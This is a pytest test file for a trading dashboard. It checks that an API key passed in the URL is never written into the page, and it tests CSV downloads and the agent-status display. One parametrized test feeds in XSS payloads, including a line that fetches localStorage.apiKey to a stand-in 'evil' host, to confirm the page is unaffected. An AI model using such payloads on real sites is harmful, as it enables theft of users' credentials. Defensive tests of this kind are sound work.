"""
The service key stays out of the dashboard page and out of every address the page builds (owner 2026-12-23).

/dashboard?key= used to be written into the page's HTML and script, so a crafted link could run script there and read the key the
browser keeps. The page is now the same whatever the address says; static/key_intake.js reads the key in the browser.

The real route body is taken from main.py and run on its own, with main.py's own top-level imports, so a name the route needs but
main.py does not import fails here too.
"""
import ast
import asyncio
import json
import os
import re
import shutil
import subprocess
import types

import pytest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PLAIN_IMPORTS = {'re', 'html', 'os', 'json', 'hmac', 'typing'}
INTAKE = '<script src="/static/key_intake.js"></script>'
GOOD = 'nk_' + 'aB3_-x' * 7 + 'Z'


@pytest.fixture(scope='module')
def render():
    with open(os.path.join(ROOT, 'main.py'), encoding='utf-8') as f:
        tree = ast.parse(f.read())
    keep = [n for n in tree.body
            if (isinstance(n, ast.Import) and {a.name for a in n.names} <= PLAIN_IMPORTS)
            or (isinstance(n, ast.ImportFrom) and n.module in PLAIN_IMPORTS)]
    route = next(n for n in tree.body if isinstance(n, ast.AsyncFunctionDef) and n.name == 'portfolio_dashboard')
    route.decorator_list = []
    ns = {'Request': object, 'HTMLResponse': lambda content=None, **kw: content}
    exec(compile(ast.Module(body=keep + [route], type_ignores=[]), 'main.py', 'exec'), ns)

    def go(**params):
        out = asyncio.run(ns['portfolio_dashboard'](types.SimpleNamespace(query_params=params)))
        return out if isinstance(out, str) else out.body.decode('utf-8')
    return go


def _node():
    exe = shutil.which('node')
    assert exe, 'node is needed for this test'
    return exe


def _inline_scripts(page):
    return re.findall(r'<script>(.*?)</script>', page, re.S)


@pytest.mark.parametrize('key', [
    GOOD,
    "';fetch('//evil/?k='+localStorage.apiKey);//",
    '"><script>alert(1)</script>',
    '</script><script>alert(1)</script>',
    '\\', 'nk_abc\u2028x', "nk_abc'", 'nk_a b', 'x' * 201,
])
def test_the_page_is_the_same_whatever_key_the_address_holds(render, key):
    assert render(key=key) == render()


def test_the_key_field_and_variable_are_filled_in_the_browser(render):
    page = render(key=GOOD)
    assert "let currentApiKey = window.nrKey ? window.nrKey() : '';" in page
    assert re.search(r'id="api-key-input"[^>]*value=""', page, re.S)


def test_no_key_is_put_in_an_address(render):
    page = render()
    assert '?key=' not in page and '&key=' not in page


def test_the_intake_script_runs_before_any_font_or_style(render):
    page = render()
    assert page.count(INTAKE) == 1
    at = page.index(INTAKE)
    assert page.index('<meta charset') < at < min(page.index('<link'), page.index('<style'))


def test_every_portfolio_request_sends_the_key_in_a_header(render):
    page = render()
    calls = [page[m.start():page.index(';', m.start())] for m in re.finditer(r'\bfetch\(', page)]
    mine = [c for c in calls if c.startswith(('fetch(`/api/portfolio/', "fetch('/api/portfolio/", 'fetch(url', 'fetch(path'))]
    for path in ('balance-summary', 'equity-curve', 'open-positions'):
        assert any(path in c for c in mine), path
    assert [c for c in mine if "'X-API-Key': currentApiKey" not in c] == []


def test_the_inline_scripts_parse(render, tmp_path):
    scripts = _inline_scripts(render())
    assert scripts
    for i, script in enumerate(scripts):
        path = tmp_path / ('inline%d.js' % i)
        path.write_text(script, encoding='utf-8')
        done = subprocess.run([_node(), '--check', str(path)], capture_output=True, text=True)
        assert done.returncode == 0, done.stderr


DOWNLOADS = r'''
const src = require('fs').readFileSync(0, 'utf8');
const out = {fetched: [], clicked: [], alerts: [], revoked: []};
const fields = {'export-month': '03', 'export-month-year': '2026', 'export-year': '2025'};
const document = {
  getElementById: id => ({value: fields[id]}),
  createElement: () => ({click() { out.clicked.push([this.href, this.download]); }, remove() {}}),
  body: {appendChild() {}},
};
let ok = true;
const fetch = async (path, opts) => { out.fetched.push([path, opts.headers]); return {ok, blob: async () => 'B'}; };
const URL = {createObjectURL: b => 'blob:' + b, revokeObjectURL: u => out.revoked.push(u)};
const waits = [];
const setTimeout = (fn, ms) => waits.push([fn, ms]);
const run = new Function('document', 'fetch', 'URL', 'setTimeout', 'alert', 'console', 'window',
  "let currentApiKey = 'nk_k';\n" + src + '\nreturn [downloadMonthlyTrades, downloadYearlyTrades];');
const window = {location: {}};
const [monthly, yearly] = run(document, fetch, URL, setTimeout, m => out.alerts.push(m), {error() {}}, window);
const settle = () => new Promise(r => setImmediate(r));
(async () => {
  await monthly(); await yearly(); await settle();
  ok = false; await monthly(); await settle();
  out.delays = waits.map(w => w[1]); waits.forEach(w => w[0]());
  out.location = window.location.href || null;
  console.log(JSON.stringify(out));
})();
'''


def test_the_csv_buttons_download_with_the_header(render):
    script = next(s for s in _inline_scripts(render()) if 'downloadMonthlyTrades' in s)
    start = re.search(r'(async )?function (downloadCsv|downloadMonthlyTrades)\b', script).start()
    part = script[start:script.index('function showError')]
    done = subprocess.run([_node(), '-e', DOWNLOADS], input=part, capture_output=True, text=True, encoding='utf-8')
    assert done.returncode == 0, done.stderr
    out = json.loads(done.stdout)
    monthly = ['/api/portfolio/trades/monthly-csv?year=2026&month=03', {'X-API-Key': 'nk_k'}]
    yearly = ['/api/portfolio/trades/yearly-csv?year=2025', {'X-API-Key': 'nk_k'}]
    assert out['fetched'] == [monthly, yearly, monthly]
    assert out['clicked'] == [['blob:B', 'trades_2026_03.csv'], ['blob:B', 'trades_2025.csv']]
    assert out['delays'] == [1000, 1000] and out['revoked'] == ['blob:B', 'blob:B']
    assert out['alerts'] == ['Could not download the file. Please try again.']
    assert out['location'] is None


# ---------------------------------------------------------------- the page's own scripts, run
RUN_DASHBOARD = r'''
const c = JSON.parse(require('fs').readFileSync(0, 'utf8'));
const vm = require('vm');
const store = Object.assign({}, c.stored || {});
const guard = () => { if (c.blocked) throw new Error('blocked'); };
const out = {sent: [], asked: 0, left: [], errors: []};
const fake = () => ({value: '', style: {}, innerHTML: '', textContent: '', className: '', dataset: {},
  classList: {add() {}, remove() {}, toggle() {}, contains: () => false}, addEventListener() {}, appendChild() {},
  removeChild() {}, remove() {}, click() {}, setAttribute() {}, scrollIntoView() {}, getContext: () => ({}),
  querySelector: () => fake(), querySelectorAll: () => []});
const made = {};
const el = id => made[id] || (made[id] = fake());
const u = new URL('https://x.test' + c.url);
const ctx = {
  URL, URLSearchParams, console: {log() {}, warn() {}, error() {}},
  document: {getElementById: el, querySelector: () => fake(), querySelectorAll: () => [], addEventListener() {},
    createElement: fake, body: fake(), documentElement: fake()},
  localStorage: {getItem: k => { guard(); return k in store ? store[k] : null; },
    setItem: (k, v) => { guard(); store[k] = String(v); }, removeItem: k => { guard(); delete store[k]; }},
  location: {pathname: u.pathname, search: u.search, hash: u.hash, origin: u.origin,
    replace: to => out.left.push(to), reload() {}},
  history: {replaceState() {}},
  confirm: () => { out.asked += 1; return c.answer !== false; },
  alert() {}, addEventListener() {}, setTimeout() {}, setInterval: () => 1, clearInterval() {},
  fetch: async (url, opts) => {
    out.sent.push([url, ((opts || {}).headers || {})['X-API-Key'] || null]);
    return {ok: true, status: 200, json: async () => ({status: 'not_initialized'})};
  },
};
ctx.window = ctx;
vm.createContext(ctx);
const settle = () => new Promise(r => setImmediate(r));
const run = src => { try { vm.runInContext(src, ctx); } catch (e) { out.errors.push(String(e)); } };
(async () => {
  c.scripts.forEach(run);
  await settle();
  if (c.typed) { el('api-key-input').value = c.typed; run('login()'); await settle(); }
  if (c.logout) { run('logout()'); await settle(); }
  out.field = el('api-key-input').value;
  out.memory = vm.runInContext('currentApiKey', ctx);
  out.stored = store.apiKey === undefined ? null : store.apiKey;
  console.log(JSON.stringify(out));
})();
'''
MINE, THEIRS = 'nk_' + 'v' * 43, 'nk_' + 'a' * 43


@pytest.fixture(scope='module')
def browse(render):
    with open(os.path.join(ROOT, 'static', 'key_intake.js'), encoding='utf-8') as f:
        scripts = [f.read()] + _inline_scripts(render())

    def go(url='/dashboard', **case):
        done = subprocess.run([_node(), '-e', RUN_DASHBOARD], input=json.dumps(dict(case, url=url, scripts=scripts)),
                              capture_output=True, text=True, encoding='utf-8')
        assert done.returncode == 0, done.stderr
        out = json.loads(done.stdout)
        assert out['errors'] == []
        return out
    return go


def _keys(out):
    return {key for _, key in out['sent']}


def test_a_link_to_another_account_does_not_change_the_dashboard_without_a_yes(browse):
    out = browse('/dashboard#key=' + THEIRS, stored={'apiKey': MINE}, answer=False)
    assert (out['asked'], _keys(out), out['stored'], out['field']) == (1, {MINE}, MINE, MINE)
    out = browse('/dashboard#key=' + THEIRS, stored={'apiKey': MINE}, answer=True)
    assert (out['asked'], _keys(out), out['stored'], out['field']) == (1, {THEIRS}, THEIRS, THEIRS)


def test_blocked_storage_still_logs_in_by_link_and_by_form(browse):
    assert _keys(browse('/dashboard#key=' + MINE, blocked=True)) == {MINE}
    out = browse(blocked=True, typed=MINE)
    assert _keys(out) == {MINE} and out['memory'] == MINE


@pytest.mark.parametrize('blocked', [False, True])
def test_logout_leaves_no_key_and_loads_a_fresh_page(browse, blocked):
    out = browse('/dashboard#key=' + MINE, blocked=blocked, logout=True)
    assert (out['stored'], out['memory'], out['field'], out['left']) == (None, '', '', ['/dashboard'])
    after = browse(stored={} if out['stored'] is None else {'apiKey': out['stored']}, blocked=blocked)
    assert (after['sent'], after['memory'], after['field']) == ([], '', '')


def test_the_start_tracking_screen_can_change_the_key(render):
    page = render()
    wizard = page[page.index('<div id="setup-wizard"'):page.index('<div id="dashboard"')]
    assert '<button class="logout-btn" onclick="logout()">Change API Key</button>' in wizard


# ---------------------------------------------------------------- the status display while new entries are closed
RUN_STATUS = r'''
const c = JSON.parse(require('fs').readFileSync(0, 'utf8'));
const made = {};
const el = id => made[id] || (made[id] = {innerHTML: '', textContent: '', className: '', style: {}, disabled: false});
const document = {getElementById: el};
const currentApiKey = 'nk_k';
const replies = [c.reply].concat(c.then || []);
const fetch = async () => {
  if (c.fail) throw new Error('offline');
  return {ok: true, status: 200, json: async () => replies.length > 1 ? replies.shift() : replies[0]};
};
const later = [];
const setTimeout = fn => later.push(fn);
console.error = () => {};
const run = new Function('document', 'fetch', 'currentApiKey', 'setTimeout', 'window',
  c.src + '\nreturn ' + c.call + ';');
(async () => {
  await run(document, fetch, currentApiKey, setTimeout, {location: {}})();
  later.splice(0).forEach(f => f());
  for (let i = 0; i < 20; i++) await new Promise(done => setImmediate(done));
  const of = id => made[id] || {style: {}};
  console.log(JSON.stringify({banner: of('agent-status-display').innerHTML, cls: of('agent-status-display').className,
    badge: of('agent-status-badge').innerHTML, details: of('agent-details').innerHTML,
    start: of('start-agent-btn').style.display, stop: of('stop-agent-btn').style.display,
    message: of('agent-message').textContent, shown: of('agent-message').style.display, colour: of('agent-message').style.background}));
})();
'''
WAITING = ('🟡 <strong>Started</strong> - New trades are not open for your account yet. We enter no new trade for you until '
           'we open them.')
READY_CLOSED = '🟡 <strong>Ready</strong> - Agent configured but stopped. New trades are not open for your account yet.'
READY = '🟡 <strong>Ready</strong> - Agent configured but stopped'
GREEN = '🟢 <strong>Agent Active</strong> - Following signals'
RENDERERS = ('displayAgentStatus', 'checkAgentStatus')


@pytest.fixture(scope='module')
def status(render):
    page = render()

    def cut(first, after):
        return page[page.index(first):page.index(after)]
    src = (cut('function apiWalletBanner', 'let agentStatusInterval') +
           cut('async function checkAgentStatus()', 'function initExportControls()'))

    def go(call, then=(), fail=False, **reply):
        done = subprocess.run([_node(), '-e', RUN_STATUS],
                              input=json.dumps({'src': src, 'call': call, 'reply': reply, 'then': list(then),
                                                'fail': fail}),
                              capture_output=True, text=True, encoding='utf-8')
        assert done.returncode == 0, done.stderr
        return json.loads(done.stdout)
    go.src = src
    return go


ON = dict(agent_configured=True, agent_active=True, expired=False, days_remaining=None)
OFF = dict(ON, agent_active=False)


@pytest.mark.parametrize('call', RENDERERS)
def test_a_started_agent_is_not_shown_as_following_while_entries_are_closed(status, call):
    out = status(call, entries_open=False, **ON)
    assert (out['banner'], out['cls']) == (WAITING, 'agent-status status-ready')
    assert out['badge'] == '🟡 Waiting'
    assert out['details'] == 'Agent is started, but new trades are not open for your account yet'
    if call == 'checkAgentStatus':
        assert (out['start'], out['stop']) == ('none', 'block')


@pytest.mark.parametrize('call', RENDERERS)
@pytest.mark.parametrize('extra', [{}, {'entries_open': True}], ids=['old answer', 'open'])
def test_open_or_unknown_is_shown_as_before(status, call, extra):
    out = status(call, **dict(ON, **extra))
    assert (out['banner'], out['badge']) == (GREEN, '🟢 Running')
    assert out['details'] == 'Agent is active and following signals'
    assert status(call, **dict(OFF, **extra))['banner'] == READY


@pytest.mark.parametrize('call', RENDERERS)
def test_a_stopped_agent_is_told_entries_are_closed(status, call):
    out = status(call, entries_open=False, **OFF)
    assert out['banner'] == READY_CLOSED
    if call == 'checkAgentStatus':
        assert (out['badge'], out['start']) == ('🟡 Ready', 'block')
        assert out['details'] == 'Agent configured - click Start. New trades are not open for your account yet'


@pytest.mark.parametrize('call', RENDERERS)
@pytest.mark.parametrize('active', [True, False])
def test_an_expired_wallet_comes_first_while_entries_are_closed(status, call, active):
    out = status(call, entries_open=False, **dict(ON, agent_active=active, expired=True, days_remaining=-1))
    assert 'API wallet expired' in out['banner'] and out['cls'] == 'agent-status status-error'
    assert (out['badge'], out['start'], out['stop']) == ('🔴 Expired', 'none', 'block' if active else 'none')


def test_the_start_button_message_says_entries_are_closed(status):
    text = 'Trading agent started. New trades are not open for your account yet.'
    out = status('startAgent', status='success', entries_open=False, message=text)
    assert (out['message'], out['colour']) == ('✅ ' + text, '#fef3c7')
    out = status('startAgent', status='success', message='Trading agent started')
    assert (out['message'], out['colour']) == ('✅ Agent started successfully!', '#d1fae5')


def test_the_closed_start_message_stays_and_the_open_one_is_hidden(status):
    closed = status('startAgent', status='success', entries_open=False, message='m')
    assert closed['shown'] == 'block'
    assert status('startAgent', status='success', message='m')['shown'] == 'none'


def test_the_empty_chart_text_does_not_ask_the_customer_to_start_trading(render):
    page = render()
    assert 'Your equity curve appears after your first trade.' in page
    assert 'Start trading to see your equity curve' not in page


# ---------------------------------------------------------------- one picture from both renderers, in every state
SOON = dict(ON, entries_blocked_by_expiry=True, days_remaining=5)
STATES = {
    'running': ON, 'running, entries open': dict(ON, entries_open=True),
    'waiting': dict(ON, entries_open=False), 'key expires soon': SOON,
    'key expires soon, closed': dict(SOON, entries_open=False),
    'expired, active': dict(ON, expired=True, days_remaining=-1, entries_blocked_by_expiry=True),
    'expired, stopped': dict(OFF, expired=True, days_remaining=-1, entries_blocked_by_expiry=True),
    'expired, active, closed': dict(ON, expired=True, days_remaining=-1, entries_open=False),
    'ready': OFF, 'ready, closed': dict(OFF, entries_open=False),
    'ready, key expires soon': dict(OFF, entries_blocked_by_expiry=True, days_remaining=3),
    'not configured': dict(agent_configured=False, agent_active=False, expired=False, days_remaining=None),
}
BUTTONS = {'running': ('none', 'block'), 'waiting': ('none', 'block'), 'key expires soon': ('none', 'block'),
           'expired, active': ('none', 'block'), 'expired, stopped': ('none', 'none'), 'ready': ('block', 'none'),
           'not configured': ('none', 'none')}


@pytest.mark.parametrize('name', STATES)
def test_the_idle_renderer_paints_what_the_full_one_paints(status, name):
    idle, full = (status(call, **STATES[name]) for call in RENDERERS)
    assert idle == full
    assert idle['banner'] and idle['badge'] and idle['details']
    assert idle['start'] in ('none', 'block') and idle['stop'] in ('none', 'block')
    if STATES[name]['agent_active']:
        assert (idle['start'], idle['stop']) == ('none', 'block')              # Stop is there whenever it is active
    if name in BUTTONS:
        assert (idle['start'], idle['stop']) == BUTTONS[name]


@pytest.mark.parametrize('call', RENDERERS)
def test_the_idle_renderer_shows_ready_and_unconfigured_as_the_full_one_did(status, call):
    out = status(call, **OFF)
    assert (out['badge'], out['details']) == ('🟡 Ready', 'Agent configured - click Start to begin trading')
    out = status(call, **STATES['not configured'])
    assert out['badge'] == '🔴 Not Configured' and 'Set up your agent first' in out['details']
    assert 'Not Configured' in out['banner'] and out['cls'] == 'agent-status status-error'


@pytest.mark.parametrize('call', RENDERERS)
@pytest.mark.parametrize('days, when', [(5, 'in 5 days'), (7, 'in 7 days'), (1, 'in 1 day'), (0, 'today')])
def test_a_key_too_close_to_expiry_is_not_shown_as_following(status, call, days, when):
    out = status(call, **dict(SOON, days_remaining=days))
    words = ('🟡 <strong>Started</strong> - your key expires %s. Renew it now: we enter no new trade until you do.'
             % when)
    assert out['banner'].startswith(words) and 'href="/setup"' in out['banner']
    assert out['cls'] == 'agent-status status-ready' and out['badge'] == '🟡 Waiting'
    assert 'Following signals' not in out['banner'] + out['details'] and 'following' not in out['details']
    assert (out['start'], out['stop']) == ('none', 'block')


@pytest.mark.parametrize('call', RENDERERS)
@pytest.mark.parametrize('extra', [{}, {'entries_blocked_by_expiry': False}, {'entries_blocked_by_expiry': None}])
def test_without_the_expiry_block_the_agent_is_green(status, call, extra):
    assert status(call, **dict(ON, days_remaining=5, **extra))['banner'].startswith(GREEN)


@pytest.mark.parametrize('call', RENDERERS)
@pytest.mark.parametrize('closed', [{}, {'entries_open': False}])
def test_an_expired_key_comes_before_the_expiry_block(status, call, closed):
    out = status(call, **dict(STATES['expired, active'], **closed))
    assert out['banner'].startswith('🔴 <strong>API wallet expired</strong>') and out['badge'] == '🔴 Expired'
    assert 'Following signals' not in out['banner'] and (out['start'], out['stop']) == ('none', 'block')


def test_a_status_read_that_fails_leaves_the_idle_tab_as_it_was(status):
    """A network blip must not paint 'Not Configured' and hide Stop under a running agent."""
    out = status('displayAgentStatus', fail=True)
    assert not out.get('banner') and not out.get('badge') and not out.get('details') and not out.get('cls')
    assert out.get('start') is None and out.get('stop') is None


def test_the_closed_start_message_goes_once_entries_are_open(status):
    start = dict(status='success', entries_open=False, message='m')
    assert status('startAgent', then=[dict(ON, entries_open=False)], **start)['shown'] == 'block'
    for later in (dict(ON, entries_open=True), ON, dict(OFF, entries_open=True)):
        assert status('startAgent', then=[later], **start)['shown'] == 'none'


# ---------------------------------------------------------------- answers that are no status, and answers out of order
RUN_STEPS = r'''
const c = JSON.parse(require('fs').readFileSync(0, 'utf8'));
const made = {};
const el = id => made[id] || (made[id] = {innerHTML: '', textContent: '', className: '', style: {}, disabled: false});
const pending = [];
const fetch = url => new Promise((resolve, reject) => pending.push({url, resolve, reject}));
const later = [];
console.error = () => {};
const fns = new Function('document', 'fetch', 'currentApiKey', 'setTimeout', 'window',
  c.src + '\nreturn {displayAgentStatus, checkAgentStatus, startAgent, stopAgent};')(
  {getElementById: el}, fetch, 'nk_k', fn => later.push(fn), {location: {}});
const settle = async () => { for (let i = 0; i < 20; i++) await new Promise(done => setImmediate(done)); };
const of = id => made[id] || {style: {}};
const shot = () => ({banner: of('agent-status-display').innerHTML || '', cls: of('agent-status-display').className || '',
  badge: of('agent-status-badge').innerHTML || '', details: of('agent-details').innerHTML || '',
  start: of('start-agent-btn').style.display || '', stop: of('stop-agent-btn').style.display || ''});
(async () => {
  const shots = [];
  for (const s of c.steps) {
    if (s.call) fns[s.call]();
    else if (s.offline !== undefined) pending[s.offline].reject(new Error('offline'));
    else if (s.timers) later.splice(0).forEach(f => f());
    else pending[s.answer].resolve({ok: s.ok !== false, status: s.status || 200, json: async () => s.body});
    await settle();
    shots.push(shot());
  }
  console.log(JSON.stringify({shots, urls: pending.map(p => p.url)}));
})();
'''


@pytest.fixture(scope='module')
def steps(status):
    def go(*todo):
        done = subprocess.run([_node(), '-e', RUN_STEPS], input=json.dumps({'src': status.src, 'steps': list(todo)}),
                              capture_output=True, text=True, encoding='utf-8')
        assert done.returncode == 0, done.stderr
        return json.loads(done.stdout)['shots']
    return go


def call(name):
    return {'call': name}


def answer(n, body, ok=True, status=200):
    return {'answer': n, 'body': body, 'ok': ok, 'status': status}


NO_STATUS = [answer(1, {'detail': 'Internal server error'}, ok=False, status=500),
             answer(1, {'error': 'Internal server error', 'message': 'boom'}, ok=False, status=500),
             answer(1, {'detail': 'Invalid API key'}, ok=False, status=401),
             answer(1, OFF, ok=False, status=500),
             answer(1, {'detail': 'odd'}), answer(1, dict(ON, agent_configured='yes')), answer(1, None),
             {'offline': 1}]


@pytest.mark.parametrize('bad', NO_STATUS, ids=['500', '500 handler', '401', '500 status-shaped', '200 no status',
                                                '200 not boolean', '200 null', 'offline'])
def test_an_answer_that_is_no_status_leaves_the_idle_tab_as_it_was(steps, bad):
    shots = steps(call('checkAgentStatus'), answer(0, ON), call('displayAgentStatus'), bad)
    running = shots[1]
    assert (running['badge'], running['start'], running['stop']) == ('🟢 Running', 'none', 'block')
    assert running['banner'] == GREEN and running['details'] == 'Agent is active and following signals'
    assert shots[-1] == running


@pytest.mark.parametrize('bad', NO_STATUS, ids=['500', '500 handler', '401', '500 status-shaped', '200 no status',
                                                '200 not boolean', '200 null', 'offline'])
def test_the_full_renderer_shows_an_answer_that_is_no_status_as_an_error_and_keeps_the_buttons(steps, bad):
    """A 401/500 with a JSON body is no status: it must not read as 'not configured' and hide Stop."""
    shots = steps(call('checkAgentStatus'), answer(0, ON), call('checkAgentStatus'), dict(bad, answer=1))
    assert shots[1]['badge'] == '🟢 Running'
    out = shots[-1]
    assert out['badge'] == '❌ Error' and (out['start'], out['stop']) == (shots[1]['start'], shots[1]['stop'])
    assert out['stop'] != 'none'


@pytest.mark.parametrize('click, said, after', [('stopAgent', OFF, '🟡 Ready'), ('startAgent', ON, '🟢 Running')])
@pytest.mark.parametrize('reader', RENDERERS)
def test_a_status_read_from_before_a_click_is_dropped(steps, click, said, after, reader):
    before = OFF if said is ON else ON
    shots = steps(call(reader), call(click), answer(1, {'status': 'success'}), answer(0, before),
                  {'timers': True}, answer(2, said))
    assert shots[3]['badge'] == ''                                  # the read from before the click paints nothing
    assert shots[-1]['badge'] == after


@pytest.mark.parametrize('reader', RENDERERS)
def test_a_status_read_from_before_the_click_was_answered_is_dropped(steps, reader):
    shots = steps(call('stopAgent'), call(reader), answer(0, {'status': 'success'}), answer(1, ON),
                  {'timers': True}, answer(2, OFF))
    assert shots[3]['badge'] == '' and shots[-1]['badge'] == '🟡 Ready'


@pytest.mark.parametrize('first, second', [RENDERERS, RENDERERS[::-1], RENDERERS[:1] * 2])
def test_an_older_status_read_does_not_paint_over_a_newer_one(steps, first, second):
    shots = steps(call(first), call(second), answer(1, OFF), answer(0, ON))
    assert shots[2]['badge'] == '🟡 Ready' and shots[3] == shots[2]


def test_a_newer_read_that_fails_does_not_drop_the_older_answer(steps):
    shots = steps(call('checkAgentStatus'), call('displayAgentStatus'),
                  answer(1, {'detail': 'x'}, ok=False, status=500), answer(0, ON))
    assert shots[2]['badge'] == '' and shots[3]['badge'] == '🟢 Running'


def test_reads_in_order_all_paint(steps):
    shots = steps(call('checkAgentStatus'), answer(0, ON), call('displayAgentStatus'), answer(1, OFF),
                  call('checkAgentStatus'), answer(2, ON))
    assert [shots[i]['badge'] for i in (1, 3, 5)] == ['🟢 Running', '🟡 Ready', '🟢 Running']
